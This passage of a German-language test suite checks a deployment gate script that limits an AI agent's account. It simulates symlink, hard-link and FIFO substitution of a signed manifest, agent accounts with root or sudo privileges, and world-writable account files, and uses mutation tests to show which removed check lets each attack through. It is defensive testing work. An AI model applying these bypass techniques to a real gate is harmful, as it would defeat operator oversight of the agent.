  });
  const fifo = () => {
    rmSync(path.join(eingang, "freigabe.manifest"));
    execFileSync("mkfifo", [path.join(eingang, "freigabe.manifest")]);
  };
  const hartlink = () => {
    const echt = path.join(t, "fremd.manifest");
    cpSync(path.join(eingang, "freigabe.manifest"), echt);
    rmSync(path.join(eingang, "freigabe.manifest"));
    execFileSync("ln", [echt, path.join(eingang, "freigabe.manifest")]);
  };
  it("FIFO statt Manifest: sofort abgelehnt, kein Hängen", () => {
    abgenommen(C1); signiere(manifest()); fifo();
    const r = spawnSync(path.join(tor, "tor.sh"), ["ausliefern"], { encoding: "utf8", timeout: 15_000 });
    expect(r.stdout).toBe("TOR ausliefern UNGUELTIG eingang\n");
  });
  it("Mutant ohne O_NONBLOCK hängt am FIFO", () => {
    abgenommen(C1); signiere(manifest()); fifo();
    mutiere("lib/einlesen.py", "os.O_NONBLOCK | ", "");
    const r = spawnSync(path.join(tor, "tor.sh"), ["ausliefern"], { encoding: "utf8", timeout: 3_000, killSignal: "SIGKILL" });
    // Leser freigeben (Schreibseite kurz öffnen), damit kein hängender Prozess zurückbleibt.
    spawnSync("bash", ["-c", `: >"${path.join(eingang, "freigabe.manifest")}"`], { timeout: 5_000 });
    expect(r.status).toBe(null);
    expect(schalterAufrufe()).toBe("");
  });
  it("harter Link (zweiter Name einer fremden Datei) ⇒ abgelehnt; Mutant ohne Linkzählung nimmt ihn an", () => {
    abgenommen(C1); signiere(manifest()); hartlink();
    expect(lauf("ausliefern").aus).toBe("TOR ausliefern UNGUELTIG eingang\n");
    mutiere("lib/einlesen.py", "st.st_nlink != 1 or ", "");
    expect(lauf("ausliefern").aus).toContain("OK ausgeliefert");
  });
  it("Verweis als Manifest: Mutant ohne O_NOFOLLOW nimmt ihn an", () => {
    abgenommen(C1); signiere(manifest());
    const echt = path.join(t, "echt.manifest");
    cpSync(path.join(eingang, "freigabe.manifest"), echt);
    rmSync(path.join(eingang, "freigabe.manifest"));
    symlinkSync(echt, path.join(eingang, "freigabe.manifest"));
    expect(lauf("ausliefern").aus).toBe("TOR ausliefern UNGUELTIG eingang\n");
    mutiere("lib/einlesen.py", "f = os.open(name, os.O_RDONLY | os.O_NOFOLLOW |", "f = os.open(name, os.O_RDONLY |");
    expect(lauf("ausliefern").aus).toContain("OK ausgeliefert");
  });
});

/* ==========================================================================
   Scheibe 3 (Nachprüfung 225b5d22): Konten, Betriebsverzeichnis mit Gruppe, Quittieren, Eingang, Installation.
   ========================================================================== */
describe.skipIf(!LINUX)("Scheibe 3, Punkt 1: Agentenkonto ist nicht root, nicht Betrieb, nicht Dienst, in keiner Rechtegruppe", () => {
  it("gültige Konten ⇒ status OK", () => {
    expect(lauf("status").aus).toMatch(/^TOR status OK /);
  });
  it.each([
    ["Agent = Betriebskonto", () => konfig({ AGENT_KONTO: "admin" })],
    ["Agent = root", () => konfig({ AGENT_KONTO: "root" })],
    ["Agent hat die Dienst-uid", () => konfig({ DIENST_UID: String(UID || 1) })],
    ["Agent hat uid 0", () => konten({ agentUid: 0 })],
    ["Agent hat die uid des Betriebskontos", () => konten({ agentUid: 4243 })],
    ["Agent hat Primärgruppe 0", () => konten({ agentGid: 0 })],
    ["Agent in docker", () => konten({ gruppen: "docker" })],
    ["Agent in sudo", () => konten({ gruppen: "sudo" })],
    ["Agent in der Gruppe des Betriebsverzeichnisses", () => {
      const vg = statSync(path.join(t, "app")).gid;
      schreibe(path.join(t, "konten/group"), lies(path.join(t, "konten/group")) + `verzgruppe:x:${vg}:agent\n`);
    }],
    ["Agent fehlt in der Kontodatenbank", () => konfig({ AGENT_KONTO: "niemand" })],
    ["zwei Konten mit der uid des Agenten", () => schreibe(path.join(t, "konten/passwd"), lies(path.join(t, "konten/passwd")) + `zwilling:x:${UID}:5::/:/bin/sh\n`)],
    ["Kontodatenbank für andere schreibbar", () => chmodSync(path.join(t, "konten/group"), 0o666)],
  ])("%s ⇒ FEHLER konten, nichts geschieht", (_n, angriff) => {
    abgenommen(C1); signiere(manifest());
    angriff();
    const vorher = schalterAufrufe();
    const r = lauf("ausliefern");
    expect(r.code).toBe(4);
    expect(r.aus).toMatch(/^TOR ausliefern FEHLER (konten|konfiguration)\b/);
    expect(schalterAufrufe()).toBe(vorher);
    expect(nummer()).toBe("0");
  });
  it.each([
    ["Gruppenprüfung", '    case "$gname" in root | sudo | wheel | admin | adm | docker | lxd | disk | shadow | "$b") return 1 ;; esac\n', "", () => konten({ gruppen: "docker" })],
    ["uid-Prüfung", "((au != 0 && au != KONF[DIENST_UID] && au != bu && ag != 0)) || return 1", ":", () => konfig({ DIENST_UID: String(UID || 1) })],
  ])("Mutant ohne %s lässt den Agenten durch", (_n, alt, neu, angriff) => {
    angriff();
    expect(lauf("status").code).toBe(4);
    mutiere("tor.sh", alt, neu);
    expect(lauf("status").aus).toMatch(/^TOR status OK /);
  });
});

describe.skipIf(!LINUX)("Scheibe 3, Punkt 2: Betriebsverzeichnis root-eigen mit Gruppe; Sicherungskonfiguration beim Betriebskonto", () => {
  const app = () => path.join(t, "app");
  it("Gruppenleserechte (0750, .env 0640) und Protokoll 0660 sind zulässig", () => {
    chmodSync(app(), 0o750);
    chmodSync(path.join(app(), ".env"), 0o640);
    schreibe(path.join(app(), "betrieb-protokoll.log"), "", 0o660);
    expect(lauf("status").aus).toMatch(/^TOR status OK /);
  });
  it.each([
    ["Protokoll für alle schreibbar", () => schreibe(path.join(app(), "betrieb-protokoll.log"), "", 0o666)],
    ["Protokoll als Verweis", () => symlinkSync(path.join(t, "sich/env"), path.join(app(), "betrieb-protokoll.log"))],
    ["Protokoll als harter Link", () => { schreibe(path.join(t, "fremd.log"), ""); linkSync(path.join(t, "fremd.log"), path.join(app(), "betrieb-protokoll.log")); }],
    ["andere Datei gruppenschreibbar", () => chmodSync(path.join(app(), "compose.override.yml"), 0o660)],
    [".env für die Gruppe schreibbar", () => chmodSync(path.join(app(), ".env"), 0o660)],
  ])("%s ⇒ FEHLER verz", (_n, angriff) => {
    angriff();
    expect(lauf("status").aus).toMatch(/^TOR status FEHLER verz\b/);
  });
  it("Mutant ohne Linkzählung des Protokolls nimmt den harten Link an", () => {
    schreibe(path.join(t, "fremd.log"), "");
    linkSync(path.join(t, "fremd.log"), path.join(app(), "betrieb-protokoll.log"));
    mutiere("tor.sh", `"$(stat -c '%u %h' -- "$e")" == "$EUID 1"`, `"$(stat -c '%u' -- "$e")" == "$EUID"`);
    expect(lauf("status").aus).toMatch(/^TOR status OK /);
  });
  it("Sicherungskonfiguration darf dem Betriebskonto gehören; der Schalter erhält das Konto", () => {
    chmodSync(path.join(t, "sich/env"), 0o600);
    abgenommen(C1); signiere(manifest());
    expect(lauf("ausliefern").aus).toContain("OK ausgeliefert");
    expect(schalterAufrufe()).toContain("CENTRIC_SICHERUNG_BENUTZER=admin");
  });
});

describe.skipIf(!LINUX)("Scheibe 3, Punkt 3: Quittieren (nur Betreiber), Rückweg nie dauerhaft gesperrt", () => {
  it("quittieren steht nicht in der sudo-Regel des Agenten", () => {
    const regel = lies(path.join(QUELLE_TOR, "sudoers.beispiel")).split("\n").filter((z) => !z.startsWith("#")).join("\n");
    expect(regel).toMatch(/tor\.sh status/);
    expect(regel).not.toMatch(/quittieren/);
  });
  it("stehender Vermerk: quittieren vermerkt den laufenden Stand, danach gehen Auslieferung und Rückweg", () => {
    ausliefern(C1, 1);
    const b1 = lies(path.join(stub, "laeuft"));
    schreibe(path.join(zustand, "laufend"), "begonnen ausliefern 2 x\n", 0o600);
    expect(lauf("rueckweg").code).toBe(4);
    const r = lauf("quittieren");
    expect(r.aus).toBe(`TOR quittieren OK quittiert bild=${b1} torbild=ja laufend=ja\n`);
    expect(existsSync(path.join(zustand, "laufend"))).toBe(false);
    expect(verlauf().split("\n").at(-2)).toMatch(new RegExp(`^quittiert 0 ${C1} [0-9a-f]{64} ${b1} \\d{8}T\\d{6}Z$`));
    ausliefern(C2, 2);
    expect(lauf("rueckweg").aus).toContain(`OK zurueck commit=${C1}`);
  });
  it("Bildabweichung (Notfall von Hand auf C1 zurück): quittieren, danach Rückweg vom quittierten Stand auf den vorigen", () => {
    const b1 = ausliefern(C1, 1);
    ausliefern(C2, 2);
    abgenommen(C3);
    schreibe(path.join(stub, "laeuft"), b1); // Betreiber hat von Hand auf C1 zurückgesetzt
    expect(lauf("rueckweg").code).toBe(4);
    expect(lauf("quittieren").aus).toContain("OK quittiert");
    signiere(manifest({ nummer: 3, commit: C3 }));
    expect(lauf("ausliefern").aus).toContain("OK ausgeliefert");
    expect(lauf("rueckweg").aus).toContain(`OK zurueck commit=${C1}`);
  });
  it("nach einem Rückweg und einer Quittung ist ein weiterer Rückweg möglich (nie dauerhaft gesperrt)", () => {
    ausliefern(C1, 1);
    const b2 = ausliefern(C2, 2);
    expect(lauf("rueckweg").aus).toContain("OK zurueck");
    expect(lauf("rueckweg").aus).toContain("ABGELEHNT schon-zurueck");
    schreibe(path.join(stub, "laeuft"), b2);
    expect(lauf("quittieren").aus).toContain("OK quittiert");
    expect(lauf("rueckweg").aus).toContain(`OK zurueck commit=${C1}`);
  });
  it("Fremdbild ohne Labels wird mit Nullen quittiert und ist kein Rückwegziel", () => {
    ausliefern(C1, 1);
    ausliefern(C2, 2);
    const fremd = "f".repeat(64);
    schreibe(path.join(stub, "bilder", fremd), `sha256:${fremd}  \n`);
    schreibe(path.join(stub, "laeuft"), "sha256:" + fremd);
    expect(lauf("quittieren").aus).toContain("torbild=nein");
    expect(lauf("rueckweg").aus).toContain(`OK zurueck commit=${C2}`);
  });
  it("nichts zu quittieren ⇒ ABGELEHNT; kein Dienst ⇒ ABGELEHNT; Verlauf unverändert", () => {
    ausliefern(C1, 1);
    const v = verlauf();
    expect(lauf("quittieren").aus).toBe("TOR quittieren ABGELEHNT nichts-zu-quittieren\n");
    rmSync(path.join(stub, "laeuft"));
    expect(lauf("quittieren").aus).toBe("TOR quittieren ABGELEHNT kein-dienst\n");
    expect(verlauf()).toBe(v);
  });
  it("Mutant ohne quittiert im Verlaufsformat: Verlauf unlesbar, Rückweg dauerhaft gesperrt", () => {
    ausliefern(C1, 1);
    ausliefern(C2, 2);
    schreibe(path.join(zustand, "laufend"), "begonnen x\n", 0o600);
    mutiere("tor.sh", "|quittiert\\ 0)", ")");
    lauf("quittieren");
    expect(lauf("rueckweg").aus).toMatch(/FEHLER verlauf/);
  });
  it("Mutant ohne Quittungsregel im Rückweg: nach Quittung gesperrt", () => {
    ausliefern(C1, 1);
    const b2 = ausliefern(C2, 2);
    lauf("rueckweg");
    schreibe(path.join(stub, "laeuft"), b2);
    lauf("quittieren");
    mutiere("tor.sh", ' || "$letzte" == quittiert\\ * ]]', " ]]");
    expect(lauf("rueckweg").aus).toContain("ABGELEHNT schon-zurueck");
  });
});

describe.skipIf(!LINUX)("Scheibe 3, Punkt 4: Eingangsverzeichnis gehört dem Agenten, 0700", () => {
  it.each([
    ["0755", () => chmodSync(eingang, 0o755)],
    ["0770", () => chmodSync(eingang, 0o770)],
    ["Verweis", () => { const echt = path.join(t, "eingang-echt"); mkdirSync(echt, { mode: 0o700 }); rmSync(eingang, { recursive: true }); symlinkSync(echt, eingang); }],
    ["fremder Eigentümer (Kontodatenbank: Agent hat andere uid)", () => konten({ agentUid: 31337 })],
  ])("Eingang %s ⇒ FEHLER eingang", (_n, angriff) => {
    angriff();
    expect(lauf("status").aus).toMatch(/^TOR status FEHLER eingang\b/);
  });
  it("Mutant ohne Rechteprüfung nimmt einen offenen Eingang an", () => {
    chmodSync(eingang, 0o777);
    mutiere("tor.sh", `[[ "$(stat -c '%u %a' -- "$EINGANG")" == "$AGENT_UID 700" ]]`, ":");
    expect(lauf("status").aus).toMatch(/^TOR status OK /);
  });
});

describe.skipIf(!LINUX)("Scheibe 3, Punkt 5: Installationsentwurf nur trocken; Rückbau aus dem Journal", () => {
  const INST = () => path.join(tor, "installieren-variante-b.sh");
  const inst = (...a) => {
    const r = spawnSync("bash", [INST(), ...a], { encoding: "utf8", timeout: 30_000 });
    return { code: r.status, aus: r.stdout + r.stderr };
  };
  const ich = execFileSync("id", ["-un"], { encoding: "utf8" }).trim();
  const skPub = () => {
    const s = (b) => { const l = Buffer.alloc(4); l.writeUInt32BE(b.length); return Buffer.concat([l, b]); };
    const blob = Buffer.concat([s(Buffer.from("sk-ssh-ed25519@openssh.com")), s(Buffer.alloc(32, 7)), s(Buffer.from("ssh:"))]);
    const f = path.join(t, "sk.pub");
    schreibe(f, `sk-ssh-ed25519@openssh.com ${blob.toString("base64")} test\n`);
    return f;
  };
  it("N-5: ausfuehren und rueckbau sind fest verweigert, unabhängig vom Konto", () => {
    for (const a of [["ausfuehren", "--agent", "x"], ["rueckbau"]]) {
      const r = inst(...a);
      expect(r.code).toBe(2);
      expect(r.aus).toContain("Variante B ist geparkt");
    }
    // Die Verweigerung hängt an keiner uid-Prüfung (auch root kommt nicht an rueckbau_jetzt).
    const text = lies(path.join(QUELLE_TOR, "installieren-variante-b.sh"));
    expect(text).toMatch(/^if \[\[ "\$MODUS" == ausfuehren \|\| "\$MODUS" == rueckbau \]\]; then\n[^\n]*geparkt[^\n]*\n  exit 2\nfi$/m);
  });
  it("trocken: Agent = Betreiber ⇒ Abbruch 3, nichts verändert", () => {
    const r = inst("trocken", "--agent", ich, "--betreiber", ich, "--verz", path.join(t, "app"), "--schluessel", skPub());
    expect(r.code).toBe(3);
    expect(r.aus).toContain("Agent ist root oder Betreiber");
    expect(r.aus).toContain("nichts verändert");
    expect(r.aus).not.toContain("PLAN:");
  });
  it("trocken: Agent in sudo/adm (wie dieses Konto) ⇒ Abbruch 3", () => {
    const gruppen = execFileSync("id", ["-Gn"], { encoding: "utf8" }).trim().split(/\s+/);
    if (!gruppen.some((g) => ["sudo", "adm", "docker", "wheel"].includes(g))) return;
    const r = inst("trocken", "--agent", ich, "--betreiber", "root", "--verz", path.join(t, "app"), "--schluessel", skPub());
    expect(r.code).toBe(3);
  });
  it("trocken: Software-Schlüssel statt Hardware ⇒ Mangel", () => {
    const r = inst("trocken", "--agent", ich, "--betreiber", ich, "--verz", path.join(t, "app"), "--schluessel", schluessel("betreiber") + ".pub");
    expect(r.aus).toContain("kein einzelner sk-ssh-ed25519-Schlüssel");
  });
  it("trocken mit gültigen Angaben zeigt den vollständigen Plan und ändert nichts (Mutant: Kontoprüfung entfernt)", () => {
    // Ein Konto ohne Rechtegruppen gibt es in der Testumgebung nicht sicher: die Kontoprüfung wird für diesen
    // Plan-Test entfernt; dass sie greift, belegen die Tests oben.
    mutiere("installieren-variante-b.sh", "  konten_pruefen; schluessel_pruefen;", "  schluessel_pruefen;");
    const sk = skPub();
    const vorher = execFileSync("find", [t, "-printf", "%p %m %s\n"], { encoding: "utf8" });
    const r = inst("trocken", "--agent", ich, "--betreiber", ich, "--verz", path.join(t, "app"), "--schluessel", sk);
    expect(r.aus).toContain("TROCKENLAUF — nichts verändert.");
    for (const w of ["Tor-Dateien", "tor.conf", "Zustand", "Betriebsverzeichnis", "Sicherung bleibt Cron", "sudo-Regel", "Selbstprüfung"]) expect(r.aus).toContain(w);
    expect(execFileSync("find", [t, "-printf", "%p %m %s\n"], { encoding: "utf8" })).toBe(vorher);
  });
  it("rueckbau-trocken ohne Journal ⇒ Abbruch 3", () => {
    if (existsSync("/var/lib/centric-tor-rueckbau")) return;
    expect(inst("rueckbau-trocken").code).toBe(3);
  });
  it("der Entwurf schreibt das Journal vor jeder Änderung und baut bei Fehlern zurück", () => {
    const text = lies(path.join(QUELLE_TOR, "installieren-variante-b.sh"));
    expect(text).toMatch(/rueckbau_jetzt; exit 4/);
    expect(text.indexOf("merke \"$VERZ\"")).toBeLessThan(text.indexOf("chown root:\"$BETREIBER\" \"$VERZ\""));
    expect(text).toContain("visudo -cqf");
  });
});

/* Nachprüfung c8f289c5 */
describe.skipIf(!LINUX)("Restbefund A: ein durch Rückweg verlassenes Bild ist nie Rückwegziel", () => {
  const ablauf = () => {
    ausliefern(C1, 1);
    ausliefern(C2, 2);
    expect(lauf("rueckweg").aus).toContain(`OK zurueck commit=${C1}`);
    schreibe(path.join(zustand, "laufend"), "begonnen ausliefern 3 abgebrochen\n", 0o600); // Abbruch
    expect(lauf("quittieren").aus).toContain("OK quittiert");
  };
  it("A, B, Rückweg→A, Abbruch, quittiert A ⇒ Rückweg führt nie auf B", () => {
    ablauf();
    const vorher = schalterAufrufe();
    expect(lauf("rueckweg").aus).toBe("TOR rueckweg ABGELEHNT kein-voriger\n");
    expect(schalterAufrufe()).toBe(vorher);
  });
  it("Mutant ohne Merkliste verlassener Bilder führt auf B", () => {
    ablauf();
    mutiere("tor.sh", ' && -z "${verlassen[$b]+x}"', "");
    expect(lauf("rueckweg").aus).toContain(`OK zurueck commit=${C2}`);
  });
});

describe.skipIf(!LINUX)("Restbefund B: Rückbau und Einrichtung handeln im Heim des Betreibers nur als Betreiber", () => {
  const koerper = (text, name) => text.slice(text.indexOf(`${name}() {`), text.indexOf("\n}\n", text.indexOf(`${name}() {`)));
  const verstoesse = (text) => ["sicherung_umstellen", "rueckbau_jetzt"].flatMap((f) => koerper(text, f).replace(/\\\n/g, " ").split("\n")
    .filter((z) => /heim\/|\.config\/centric-sicherung|sicherungskonfig\)|"\$k"/.test(z))
    .filter((z) => !/als_betreiber|^\s*(local|heim=)|crontab -u/.test(z)));
  it("jeder Zugriff auf Pfade unter dem Heim läuft über als_betreiber (runuser)", () => {
    const text = lies(path.join(QUELLE_TOR, "installieren-variante-b.sh"));
    expect(text).toMatch(/als_betreiber\(\) \{ runuser -u "\$BETREIBER" --/);
    expect(verstoesse(text)).toEqual([]);
    expect(koerper(text, "rueckbau_jetzt")).toContain("als_betreiber sh -c 'cat >\"$1\"' _ \"$(sicherungskonfig)\"");
    expect(koerper(text, "rueckbau_jetzt")).toContain("als_betreiber rm -f --");
  });
  it.each([
    ["Löschen der Pfeffer-Datei als root", "als_betreiber rm -f --", "rm -f --"],
    ["Zurückschreiben der Konfiguration als root", `als_betreiber sh -c 'cat >"$1"' _ "$(sicherungskonfig)"`, `cp -- "$JOURNAL/betreiber-konfig" "$(sicherungskonfig)"`],
    ["Sichern der Konfiguration als root", 'als_betreiber cat -- "$k"', 'cat -- "$k"'],
  ])("Mutant: %s fällt auf", (_n, alt, neu) => {
    const text = lies(path.join(QUELLE_TOR, "installieren-variante-b.sh"));
    expect(text.includes(alt)).toBe(true);
    expect(verstoesse(text.replace(alt, neu)).length).toBeGreaterThan(0);
  });
});
